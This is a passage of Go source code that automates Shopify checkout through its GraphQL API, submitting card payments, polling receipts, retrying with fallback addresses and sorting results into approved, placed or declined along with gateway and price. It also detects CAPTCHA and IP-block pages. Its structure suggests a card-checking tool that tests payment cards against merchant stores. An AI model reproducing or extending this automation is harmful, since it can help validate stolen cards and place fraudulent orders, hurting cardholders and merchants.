					"note":                  submitVariables["input"].(map[string]interface{})["note"],
					"localizationExtension": submitVariables["input"].(map[string]interface{})["localizationExtension"],
					"nonNegotiableTerms":    nil,
					"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
					"scriptFingerprint":     submitVariables["input"].(map[string]interface{})["scriptFingerprint"],
					"cartMetafields":        []interface{}{},
				},
				"attemptToken": fmt.Sprintf("%s-d%d", attemptToken, rand.Intn(9000)+1000),
				"metafields":   []interface{}{},
				"analytics":    map[string]interface{}{"requestUrl": chkFinalURL},
			}
			dsd := map[string]interface{}{"query": mutationSubmit, "variables": dsv, "operationName": "SubmitForCompletion"}
			_, dst, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, dsd, 1)

			var djr map[string]interface{}
			if err := json.Unmarshal([]byte(dst), &djr); err == nil {
				if dsr, ok := djr["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
					drt, _ := dsr["__typename"].(string)
					if drt == "SubmitSuccess" || drt == "SubmittedForCompletion" || drt == "SubmitAlreadyAccepted" {
						return true, "ORDER_PLACED", totalPrice
					} else if drt == "SubmitFailed" {
						dfr, _ := dsr["reason"].(string)
						if dfr == "" {
							dfr = "DECLINED"
						}
						return false, extractCleanResponse(dfr), totalPrice
					} else if drt == "SubmitRejected" {
						if errs, ok := dsr["errors"].([]interface{}); ok && len(errs) > 0 {
							if de, ok := errs[0].(map[string]interface{}); ok {
								dm, _ := de["localizedMessage"].(string)
								if dm == "" {
									dm, _ = de["nonLocalizedMessage"].(string)
								}
								if dm == "" {
									dm, _ = de["code"].(string)
								}
								return false, extractCleanResponse(dm), totalPrice
							}
						}
					}
				}
			}
			return false, "CARD_DECLINED", totalPrice
		}

		// Physical path
		fp1 := map[string]string{"operationName": "Proposal"}
		fd1 := map[string]interface{}{
			"query": queryProposalShipping,
			"variables": map[string]interface{}{
				"sessionInput": map[string]interface{}{"sessionToken": sst},
				"queueToken":   queueToken,
				"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
				"delivery": map[string]interface{}{
					"deliveryLines": []interface{}{
						map[string]interface{}{
							"destination": map[string]interface{}{
								"partialStreetAddress": map[string]interface{}{
									"address1":    street,
									"address2":    address2,
									"city":        city,
									"countryCode": countryCode,
									"postalCode":  sZip,
									"firstName":   firstName,
									"lastName":    lastName,
									"zoneCode":    state,
									"phone":       phone,
								},
							},
							"selectedDeliveryStrategy": map[string]interface{}{
								"deliveryStrategyMatchingConditions": map[string]interface{}{
									"estimatedTimeInTransit": map[string]interface{}{"any": true},
									"shipments":              map[string]interface{}{"any": true},
								},
								"options": map[string]interface{}{},
							},
							"targetMerchandiseLines": map[string]interface{}{"any": true},
							"deliveryMethodTypes":    []string{"SHIPPING"},
							"expectedTotalPrice":     map[string]interface{}{"any": true},
							"destinationChanged":     false,
						},
					},
					"noDeliveryRequired":    []interface{}{},
					"useProgressiveRates":   false,
					"supportsSplitShipping": true,
				},
				"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
				"merchandise": map[string]interface{}{
					"merchandiseLines": []interface{}{
						map[string]interface{}{
							"stableId": sidVal,
							"merchandise": map[string]interface{}{
								"productVariantReference": map[string]interface{}{
									"id":                fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
									"variantId":         fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
									"properties":        []interface{}{},
									"sellingPlanId":     nil,
									"sellingPlanDigest": nil,
								},
							},
							"quantity":             map[string]interface{}{"items": map[string]interface{}{"value": 1}},
							"expectedTotalPrice":   map[string]interface{}{"any": true},
							"lineComponentsSource": nil,
							"lineComponents":       []interface{}{},
						},
					},
				},
				"payment": map[string]interface{}{
					"totalAmount":  map[string]interface{}{"any": true},
					"paymentLines": []interface{}{},
					"billingAddress": map[string]interface{}{
						"streetAddress": map[string]interface{}{"address1": "", "city": "", "countryCode": countryCode, "lastName": "", "zoneCode": "ENG", "phone": ""},
					},
				},
				"buyerIdentity": map[string]interface{}{
					"customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": countryCode},
					"email":             email,
					"emailChanged":      false,
					"phoneCountryCode":  countryCode,
					"marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
					"shopPayOptInPhone": map[string]interface{}{"countryCode": countryCode},
					"rememberMe":        false,
				},
				"tip":                      map[string]interface{}{"tipLines": []interface{}{}},
				"taxes":                    map[string]interface{}{"proposedAllocations": nil, "proposedTotalAmount": map[string]interface{}{"value": map[string]interface{}{"amount": "0", "currencyCode": currency}}, "proposedTotalIncludedAmount": nil, "proposedMixedStateTotalAmount": nil, "proposedExemptions": []interface{}{}},
				"note":                     map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
				"localizationExtension":    map[string]interface{}{"fields": []interface{}{}},
				"nonNegotiableTerms":       nil,
				"scriptFingerprint":        map[string]interface{}{"signature": nil, "signatureUuid": nil, "lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{}, "shippingScriptChanges": []interface{}{}},
				"optionalDuties":           map[string]interface{}{"buyerRefusesDuties": false},
				"transformerFingerprintV2": transformerFingerprintV2,
			},
			"operationName": "Proposal",
		}
		_, tp1, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, fp1, headers, fd1, 1)

		newStrat := deliveryStrategy
		newShip := shippingAmount
		newTax := taxAmount
		newRun := runningTotal

		var jp1 map[string]interface{}
		if err := json.Unmarshal([]byte(tp1), &jp1); err == nil {
			if sell1, ok := jp1["data"].(map[string]interface{})["session"].(map[string]interface{})["negotiate"].(map[string]interface{})["result"].(map[string]interface{})["sellerProposal"].(map[string]interface{}); ok {
				if del1, ok := sell1["delivery"].(map[string]interface{}); ok {
					if dLines, ok := del1["deliveryLines"].([]interface{}); ok && len(dLines) > 0 {
						if dlMap, ok := dLines[0].(map[string]interface{}); ok {
							if avail1, ok := dlMap["availableDeliveryStrategies"].([]interface{}); ok && len(avail1) > 0 {
								if asMap, ok := avail1[0].(map[string]interface{}); ok {
									if h, ok := asMap["handle"].(string); ok && h != "" {
										newStrat = h
									}
									if amt, ok := asMap["amount"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok {
										if f, err := strconv.ParseFloat(amt, 64); err == nil {
											newShip = f
										}
									}
								}
							}
						}
					}
				}
				if tax1, ok := sell1["tax"].(map[string]interface{}); ok {
					if tot, ok := tax1["totalTaxAmount"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok {
						if f, err := strconv.ParseFloat(tot, 64); err == nil {
							newTax = f
						}
					}
				}
				if rt1, ok := sell1["runningTotal"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok && rt1 != "" {
					newRun = rt1
				}
			}
		}

		// Step 2
		jsonData["query"] = queryProposalDelivery
		dLines := jsonData["variables"].(map[string]interface{})["delivery"].(map[string]interface{})["deliveryLines"].([]interface{})
		if len(dLines) > 0 {
			dlMap := dLines[0].(map[string]interface{})
			dlMap["selectedDeliveryStrategy"] = map[string]interface{}{
				"deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
				"options":                  map[string]interface{}{},
			}
			dlMap["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}}
			dlMap["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", newShip), "currencyCode": currency}}
			dlMap["destinationChanged"] = false
		}
		_, _, _ = makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "Proposal"}, headers, jsonData, 1)

		// Step 3
		rf, _ := strconv.ParseFloat(newRun, 64)
		newTP := fmt.Sprintf("%.2f", rf+newShip+newTax)

		nsv := map[string]interface{}{
			"input": map[string]interface{}{
				"sessionInput": map[string]interface{}{"sessionToken": sst},
				"queueToken":   queueToken,
				"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
				"delivery": map[string]interface{}{
					"deliveryLines": []interface{}{
						map[string]interface{}{
							"destination": map[string]interface{}{
								"streetAddress": map[string]interface{}{
									"address1":    street,
									"address2":    address2,
									"city":        city,
									"countryCode": countryCode,
									"postalCode":  sZip,
									"firstName":   firstName,
									"lastName":    lastName,
									"zoneCode":    state,
									"phone":       phone,
								},
							},
							"selectedDeliveryStrategy": map[string]interface{}{
								"deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
								"options":                  map[string]interface{}{"phone": phone},
							},
							"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
							"deliveryMethodTypes":    []string{"SHIPPING"},
							"expectedTotalPrice":     map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", newShip), "currencyCode": currency}},
							"destinationChanged":     false,
						},
					},
					"noDeliveryRequired":    []interface{}{},
					"useProgressiveRates":   true,
					"supportsSplitShipping": true,
				},
				"merchandise": submitVariables["input"].(map[string]interface{})["merchandise"],
				"payment": map[string]interface{}{
					"totalAmount": map[string]interface{}{"any": true},
					"paymentLines": []interface{}{
						map[string]interface{}{
							"paymentMethod": map[string]interface{}{
								"directPaymentMethod": map[string]interface{}{
									"paymentMethodIdentifier": paymentIdentifier,
									"sessionId":               token,
									"billingAddress": map[string]interface{}{
										"streetAddress": map[string]interface{}{
											"address1":    street,
											"address2":    address2,
											"city":        city,
											"countryCode": countryCode,
											"postalCode":  sZip,
											"firstName":   firstName,
											"lastName":    lastName,
											"zoneCode":    state,
											"phone":       phone,
										},
									},
									"cardSource": nil,
								},
							},
							"amount": map[string]interface{}{"any": true},
							"dueAt":  nil,
						},
					},
					"billingAddress": map[string]interface{}{
						"streetAddress": map[string]interface{}{
							"address1":    street,
							"address2":    address2,
							"city":        city,
							"countryCode": countryCode,
							"postalCode":  sZip,
							"firstName":   firstName,
							"lastName":    lastName,
							"zoneCode":    state,
							"phone":       phone,
						},
					},
				},
				"buyerIdentity": submitVariables["input"].(map[string]interface{})["buyerIdentity"],
				"taxes": map[string]interface{}{
					"proposedAllocations":           nil,
					"proposedTotalAmount":           map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", newTax), "currencyCode": currency}},
					"proposedTotalIncludedAmount":   nil,
					"proposedMixedStateTotalAmount": nil,
					"proposedExemptions":            []interface{}{},
				},
				"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
				"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
				"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
				"nonNegotiableTerms":    nil,
				"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
			},
			"attemptToken": attemptToken,
			"metafields":   []interface{}{},
			"analytics":    map[string]interface{}{"requestUrl": chkFinalURL},
		}

		nsd := map[string]interface{}{"query": mutationSubmit, "variables": nsv, "operationName": "SubmitForCompletion"}
		_, ts, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, nsd, 1)
		tsTrimmed := strings.TrimSpace(ts)
		if tsTrimmed == "" || strings.HasPrefix(strings.ToLower(tsTrimmed), "<") {
			return false, "Delivery options changed, please retry", newTP
		}

		var js map[string]interface{}
		if err := json.Unmarshal([]byte(ts), &js); err == nil {
			if sds, ok := js["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
				rts, _ := sds["__typename"].(string)
				if rts == "SubmitSuccess" || rts == "SubmittedForCompletion" || rts == "SubmitAlreadyAccepted" {
					if rcs, ok := sds["receipt"].(map[string]interface{}); ok {
						if rcs["__typename"] == "ProcessedReceipt" {
							return true, "ORDER_PLACED", newTP
						}
						rid2, _ := rcs["id"].(string)
						if rid2 != "" {
							if handled, msg := pollReceipt(ctx, client, &cookies, graphqlURL, sst, rid2, headers); handled {
								return true, msg, newTP
							}

							return false, "Poll timeout", newTP
						}
					}
				} else if rts == "SubmitRejected" {
					if errs, ok := sds["errors"].([]interface{}); ok && len(errs) > 0 {
						if es, ok := errs[0].(map[string]interface{}); ok {
							cs, _ := es["localizedMessage"].(string)
							if cs == "" {
								cs, _ = es["nonLocalizedMessage"].(string)
							}
							if cs == "" {
								cs, _ = es["code"].(string)
							}
							cCode, _ := es["code"].(string)
							chk := strings.ToLower(cs + " " + strings.ReplaceAll(cCode, "_", " "))
							if strings.Contains(chk, "missing credit card session") || strings.Contains(chk, "credit card session information") {
								cs = "CARD_DECLINED"
							}
							return false, cs, newTP
						}
					}
				} else if rts == "SubmitFailed" {
					reason, _ := sds["reason"].(string)
					if reason == "" {
						reason = "Payment failed"
					}
					return false, reason, newTP
				}
			}
		}

		return false, "Delivery options changed, please retry", newTP
	}

	addrFallbackSubmit := func(fbAddr Address) (bool, string, string, string, string) {
		fcc := fbAddr.CountryCode
		fph := fbAddr.Phone
		fst := fbAddr.Address1
		fci := fbAddr.City
		fzn := fbAddr.ZoneCode
		fzip := fbAddr.PostalCode

		// Step 1
		fd := map[string]interface{}{
			"query": queryProposalShipping,
			"variables": map[string]interface{}{
				"sessionInput": map[string]interface{}{"sessionToken": sst},
				"queueToken":   queueToken,
				"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
				"delivery": map[string]interface{}{
					"deliveryLines": []interface{}{
						map[string]interface{}{
							"destination": map[string]interface{}{
								"partialStreetAddress": map[string]interface{}{
									"address1":    fst,
									"address2":    address2,
									"city":        fci,
									"countryCode": fcc,
									"postalCode":  fzip,
									"firstName":   firstName,
									"lastName":    lastName,
									"zoneCode":    fzn,
									"phone":       fph,
								},
							},
							"selectedDeliveryStrategy": map[string]interface{}{
								"deliveryStrategyMatchingConditions": map[string]interface{}{
									"estimatedTimeInTransit": map[string]interface{}{"any": true},
									"shipments":              map[string]interface{}{"any": true},
								},
								"options": map[string]interface{}{},
							},
							"targetMerchandiseLines": map[string]interface{}{"any": true},
							"deliveryMethodTypes":    []string{"SHIPPING"},
							"expectedTotalPrice":     map[string]interface{}{"any": true},
							"destinationChanged":     true,
						},
					},
					"noDeliveryRequired":    []interface{}{},
					"useProgressiveRates":   false,
					"supportsSplitShipping": true,
				},
				"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
				"merchandise": map[string]interface{}{
					"merchandiseLines": []interface{}{
						map[string]interface{}{
							"stableId": sidVal,
							"merchandise": map[string]interface{}{
								"productVariantReference": map[string]interface{}{
									"id":                fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
									"variantId":         fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
									"properties":        []interface{}{},
									"sellingPlanId":     nil,
									"sellingPlanDigest": nil,
								},
							},
							"quantity":             map[string]interface{}{"items": map[string]interface{}{"value": 1}},
							"expectedTotalPrice":   map[string]interface{}{"any": true},
							"lineComponentsSource": nil,
							"lineComponents":       []interface{}{},
						},
					},
				},
				"payment": map[string]interface{}{
					"totalAmount":  map[string]interface{}{"any": true},
					"paymentLines": []interface{}{},
					"billingAddress": map[string]interface{}{
						"streetAddress": map[string]interface{}{"address1": "", "city": "", "countryCode": fcc, "lastName": "", "zoneCode": fzn, "phone": ""},
					},
				},
				"buyerIdentity": map[string]interface{}{
					"customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": fcc},
					"email":             email,
					"emailChanged":      false,
					"phoneCountryCode":  fcc,
					"marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
					"shopPayOptInPhone": map[string]interface{}{"countryCode": fcc},
					"rememberMe":        false,
				},
				"tip":                      map[string]interface{}{"tipLines": []interface{}{}},
				"taxes":                    map[string]interface{}{"proposedAllocations": nil, "proposedTotalAmount": map[string]interface{}{"value": map[string]interface{}{"amount": "0", "currencyCode": currency}}, "proposedTotalIncludedAmount": nil, "proposedMixedStateTotalAmount": nil, "proposedExemptions": []interface{}{}},
				"note":                     map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
				"localizationExtension":    map[string]interface{}{"fields": []interface{}{}},
				"nonNegotiableTerms":       nil,
				"scriptFingerprint":        map[string]interface{}{"signature": nil, "signatureUuid": nil, "lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{}, "shippingScriptChanges": []interface{}{}},
				"optionalDuties":           map[string]interface{}{"buyerRefusesDuties": false},
				"transformerFingerprintV2": transformerFingerprintV2,
			},
			"operationName": "Proposal",
		}

		_, tp1, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "Proposal"}, headers, fd, 1)
		newStrat := deliveryStrategy
		newShip := 0.0
		newTax := taxAmount

		var jp1 map[string]interface{}
		if err := json.Unmarshal([]byte(tp1), &jp1); err == nil {
			if sell1, ok := jp1["data"].(map[string]interface{})["session"].(map[string]interface{})["negotiate"].(map[string]interface{})["result"].(map[string]interface{})["sellerProposal"].(map[string]interface{}); ok {
				if del1, ok := sell1["delivery"].(map[string]interface{}); ok {
					if dLines, ok := del1["deliveryLines"].([]interface{}); ok && len(dLines) > 0 {
						if dlMap, ok := dLines[0].(map[string]interface{}); ok {
							if avail1, ok := dlMap["availableDeliveryStrategies"].([]interface{}); ok && len(avail1) > 0 {
								if asMap, ok := avail1[0].(map[string]interface{}); ok {
									if h, ok := asMap["handle"].(string); ok && h != "" {
										newStrat = h
									}
									if amt, ok := asMap["amount"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok {
										if f, err := strconv.ParseFloat(amt, 64); err == nil {
											newShip = f
										}
									}
								}
							}
						}
					}
				}
				if tax1, ok := sell1["tax"].(map[string]interface{}); ok {
					if tot, ok := tax1["totalTaxAmount"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok {
						if f, err := strconv.ParseFloat(tot, 64); err == nil {
							newTax = f
						}
					}
				}
			}
		}

		// Step 2
		fd["query"] = queryProposalDelivery
		dLines := fd["variables"].(map[string]interface{})["delivery"].(map[string]interface{})["deliveryLines"].([]interface{})
		if len(dLines) > 0 {
			dlMap := dLines[0].(map[string]interface{})
			dlMap["selectedDeliveryStrategy"] = map[string]interface{}{
				"deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
				"options":                  map[string]interface{}{},
			}
			dlMap["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}}
			dlMap["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", newShip), "currencyCode": currency}}
			dlMap["destinationChanged"] = false
		}
		fd["variables"].(map[string]interface{})["payment"].(map[string]interface{})["billingAddress"] = map[string]interface{}{
			"streetAddress": map[string]interface{}{
				"address1":    fst,
				"address2":    address2,
				"city":        fci,
				"countryCode": fcc,
				"postalCode":  fzip,
				"firstName":   firstName,
				"lastName":    lastName,
				"zoneCode":    fzn,
				"phone":       fph,
			},
		}
		_, _, _ = makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "Proposal"}, headers, fd, 1)

		// Step 3
		fbBill := map[string]interface{}{
			"address1":    fst,
			"address2":    address2,
			"city":        fci,
			"countryCode": fcc,
			"postalCode":  fzip,
			"firstName":   firstName,
			"lastName":    lastName,
			"zoneCode":    fzn,
			"phone":       fph,
		}

		fbSV := map[string]interface{}{
			"input": map[string]interface{}{
				"sessionInput": map[string]interface{}{"sessionToken": sst},
				"queueToken":   queueToken,
				"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
				"delivery": map[string]interface{}{
					"deliveryLines": []interface{}{
						map[string]interface{}{
							"destination": map[string]interface{}{"streetAddress": fbBill},
							"selectedDeliveryStrategy": map[string]interface{}{
								"deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
								"options":                  map[string]interface{}{"phone": fph},
							},
							"expectedTotalPrice": map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", newShip), "currencyCode": currency}},
						},
					},
				},
				"merchandise": submitVariables["input"].(map[string]interface{})["merchandise"],
				"payment": map[string]interface{}{
					"totalAmount": map[string]interface{}{"any": true},
					"paymentLines": []interface{}{
						map[string]interface{}{
							"paymentMethod": map[string]interface{}{
								"directPaymentMethod": map[string]interface{}{
									"paymentMethodIdentifier": paymentIdentifier,
									"sessionId":               token,
									"billingAddress":          map[string]interface{}{"streetAddress": fbBill},
									"cardSource":              nil,
								},
							},
							"amount": map[string]interface{}{"any": true},
							"dueAt":  nil,
						},
					},
					"billingAddress": map[string]interface{}{"streetAddress": fbBill},
				},
				"buyerIdentity": map[string]interface{}{
					"customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": fcc},
					"phoneCountryCode":  fcc,
					"shopPayOptInPhone": map[string]interface{}{"number": fph, "countryCode": fcc},
				},
				"taxes": map[string]interface{}{
					"proposedAllocations":           nil,
					"proposedTotalAmount":           map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", newTax), "currencyCode": currency}},
					"proposedTotalIncludedAmount":   nil,
					"proposedMixedStateTotalAmount": nil,
					"proposedExemptions":            []interface{}{},
				},
			},
			"attemptToken": submitVariables["attemptToken"],
			"metafields":   []interface{}{},
			"analytics":    map[string]interface{}{"requestUrl": chkFinalURL},
		}

		fbSubmit := map[string]interface{}{
			"query":         mutationSubmit,
			"variables":     fbSV,
			"operationName": "SubmitForCompletion",
		}

		_, fbTxt, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, fbSubmit, 1)
		var fj map[string]interface{}
		if err := json.Unmarshal([]byte(fbTxt), &fj); err == nil {
			if fsr, ok := fj["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
				ft, _ := fsr["__typename"].(string)
				if ft == "SubmitSuccess" || ft == "SubmitAlreadyAccepted" || ft == "SubmitSuccessWithReceipt" {
					return true, "Approved", gateway, totalPrice, currency
				} else if ft == "SubmitFailed" {
					if errs, ok := fsr["errors"].([]interface{}); ok {
						for _, e := range errs {
							if em, ok := e.(map[string]interface{}); ok {
								ec, _ := em["code"].(string)
								ed, _ := em["localizedMessage"].(string)
								if ed == "" {
									ed, _ = em["message"].(string)
								}
								if ec != "" {
									if ed != "" {
										return false, ed, gateway, totalPrice, currency
									}
									return false, ec, gateway, totalPrice, currency
								}
							}
						}
					}
					return false, "Submit Failed", gateway, totalPrice, currency
				} else if ft == "SubmitRejected" {
					if errs, ok := fsr["errors"].([]interface{}); ok {
						for _, e := range errs {
							if em, ok := e.(map[string]interface{}); ok {
								ec, _ := em["code"].(string)
								ed, _ := em["localizedMessage"].(string)
								if ed == "" {
									ed, _ = em["message"].(string)
								}
								if cm, exists := codeMap[ec]; exists {
									return false, cm, gateway, totalPrice, currency
								}
								if ec != "" {
									return false, ec, gateway, totalPrice, currency
								}
							}
						}
					}
					return false, "Submit Rejected", gateway, totalPrice, currency
				}
			}
		}

		return false, "Submit Rejected", gateway, totalPrice, currency
	}

	_, text, _ = makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, submitJSONData, 1)

	if isCaptchaRequired(text) {
		return false, "CAPTCHA_REQUIRED on submit", gateway, totalPrice, currency
	}

	if strings.Contains(text, "Your order total has changed.") || strings.Contains(text, `"ORDER_TOTAL_CHANGED"`) {
		newTotal := ""
		var tj map[string]interface{}
		if err := json.Unmarshal([]byte(text), &tj); err == nil {
			if sr, ok := tj["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
				seller, _ := sr["sellerProposal"].(map[string]interface{})
				for _, k := range []string{"runningTotal", "totalAmount", "total"} {
					if v, ok := seller[k].(map[string]interface{}); ok {
						if val, ok := v["value"].(map[string]interface{}); ok {
							if amt, ok := val["amount"].(string); ok && amt != "" {
								newTotal = amt
								break
							}
						}
					}
				}
			}
		}
		if newTotal == "" {
			m1 := regexp.MustCompile(`"(?:runningTotal|totalAmount)"[^}]{0,200}?"amount"\s*:\s*"([0-9]+\.[0-9]+)"`).FindStringSubmatch(text)
			if len(m1) > 1 {
				newTotal = m1[1]
			}
		}
		if newTotal != "" {
			newTax := taxAmount
			var tj2 map[string]interface{}
			if err := json.Unmarshal([]byte(text), &tj2); err == nil {
				if sr2, ok := tj2["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
					if sel2, ok := sr2["sellerProposal"].(map[string]interface{}); ok {
						if tax2, ok := sel2["tax"].(map[string]interface{}); ok && tax2["__typename"] == "FilledTaxTerms" {
							if ta2, ok := tax2["totalTaxAmount"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok {
								if f, err := strconv.ParseFloat(ta2, 64); err == nil {
									newTax = f
								}
							}
						}
					}
				}
			}
			ntFloat, _ := strconv.ParseFloat(newTotal, 64)
			newFull := fmt.Sprintf("%.2f", ntFloat+shippingAmount+newTax)
			runningTotal = newTotal
			taxAmount = newTax
			totalPrice = newFull

			submitVariables["input"].(map[string]interface{})["taxes"].(map[string]interface{})["proposedTotalAmount"] = map[string]interface{}{
				"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", newTax), "currencyCode": currency},
			}
			submitJSONData["variables"] = submitVariables
			_, text, _ = makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, submitJSONData, 1)
			if strings.Contains(text, "Your order total has changed.") || strings.Contains(text, `"ORDER_TOTAL_CHANGED"`) {
				return false, "ORDER_TOTAL_CHANGED", gateway, totalPrice, currency
			}
		} else {
			return false, "ORDER_TOTAL_CHANGED", gateway, totalPrice, currency
		}
	}

	if strings.Contains(text, "The requested payment method is not available.") {
		return false, "Payment method not available", gateway, totalPrice, currency
	}

	trimmedSubmit := strings.TrimSpace(text)
	if trimmedSubmit == "" {
		return false, "Empty response from site (Submit step)", gateway, totalPrice, currency
	}
	if strings.HasPrefix(strings.ToLower(trimmedSubmit), "<!doctype") || strings.HasPrefix(strings.ToLower(trimmedSubmit), "<html") || strings.HasPrefix(strings.ToLower(trimmedSubmit), "<?xml") {
		return false, "Site returned HTML block page (rate-limited or IP blocked)", gateway, totalPrice, currency
	}

	var submitRespJSON map[string]interface{}
	if err := json.Unmarshal([]byte(text), &submitRespJSON); err != nil {
		return false, fmt.Sprintf("Invalid JSON in submit response: %s", text[:min(len(text), 100)]), gateway, totalPrice, currency
	}

	submitData, _ := submitRespJSON["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{})
	if submitData == nil {
		if errors, ok := submitRespJSON["errors"].([]interface{}); ok {
			for _, e := range errors {
				if em, ok := e.(map[string]interface{}); ok {
					if c, ok := em["code"].(string); ok && c != "" {
						return false, c, gateway, totalPrice, currency
					}
				}
			}
		}
		return false, "Empty submit response", gateway, totalPrice, currency
	}

	resultType, _ := submitData["__typename"].(string)
	var rid string

	if resultType == "SubmitSuccess" || resultType == "SubmittedForCompletion" || resultType == "SubmitAlreadyAccepted" {
		receipt, _ := submitData["receipt"].(map[string]interface{})
		if receipt != nil {
			recType, _ := receipt["__typename"].(string)
			if recType == "ProcessedReceipt" {
				return true, "ORDER_PLACED", gateway, totalPrice, currency
			}
			rid, _ = receipt["id"].(string)
		} else {
			return false, "SubmitSuccess but no receipt", gateway, totalPrice, currency
		}
	} else if resultType == "SubmitFailed" {
		reason, _ := submitData["reason"].(string)
		reasonLower := strings.ToLower(reason)
		isDeliveryFailed := strings.Contains(reasonLower, "delivery details may have changed") ||
			strings.Contains(reasonLower, "verify your shipping") ||
			strings.Contains(reasonLower, "shipping method") ||
			strings.Contains(reasonLower, "delivery_line_detail") ||
			strings.Contains(reasonLower, "delivery_delivery_line_detail")

		if isDeliveryFailed {
			ok3, msg3, tp3 := repropAndSubmit()
			if ok3 {
				return true, msg3, gateway, tp3, currency
			}
			return false, msg3, gateway, tp3, currency
		}
		return false, extractCleanResponse(reason), gateway, totalPrice, currency

	} else if resultType == "SubmitRejected" {
		errors, _ := submitData["errors"].([]interface{})
		if len(errors) > 0 {
			for _, errItem := range errors {
				eMap, _ := errItem.(map[string]interface{})
				if eMap == nil {
					continue
				}
				code, _ := eMap["code"].(string)
				locMsg, _ := eMap["localizedMessage"].(string)
				nonLocMsg, _ := eMap["nonLocalizedMessage"].(string)
				locMsgLower := strings.ToLower(locMsg + " " + nonLocMsg)

				isDeliveryChanged := code == "DELIVERY_DELIVERY_LINE_DETAIL_CHANGED" ||
					code == "DELIVERY_LINE_DETAIL_CHANGED" ||
					code == "DELIVERY_DELIVERY_LINE_DETAILS_CHANGED" ||
					strings.Contains(locMsgLower, "delivery details may have changed") ||
					strings.Contains(locMsgLower, "verify your shipping") ||
					strings.Contains(locMsgLower, "shipping method") ||
					strings.Contains(strings.ToLower(code), "delivery_line_detail")

				if isDeliveryChanged {
					okReprop, msgReprop, tpReprop := repropAndSubmit()
					return okReprop, msgReprop, gateway, tpReprop, currency
				}

				if code == "ORDER_TOTAL_CHANGED" {
					newTotal3 := ""
					if seller3, ok := submitData["sellerProposal"].(map[string]interface{}); ok {
						for _, k3 := range []string{"runningTotal", "totalAmount", "total"} {
							if v3, ok := seller3[k3].(map[string]interface{}); ok {
								if val, ok := v3["value"].(map[string]interface{}); ok {
									if amt, ok := val["amount"].(string); ok && amt != "" {
										newTotal3 = amt
										break
									}
								}
							}
						}
					}
					if newTotal3 == "" {
						m3 := regexp.MustCompile(`"(?:runningTotal|totalAmount)"[^}]{0,200}?"amount"\s*:\s*"([0-9]+\.[0-9]+)"`).FindStringSubmatch(text)
						if len(m3) > 1 {
							newTotal3 = m3[1]
						}
					}
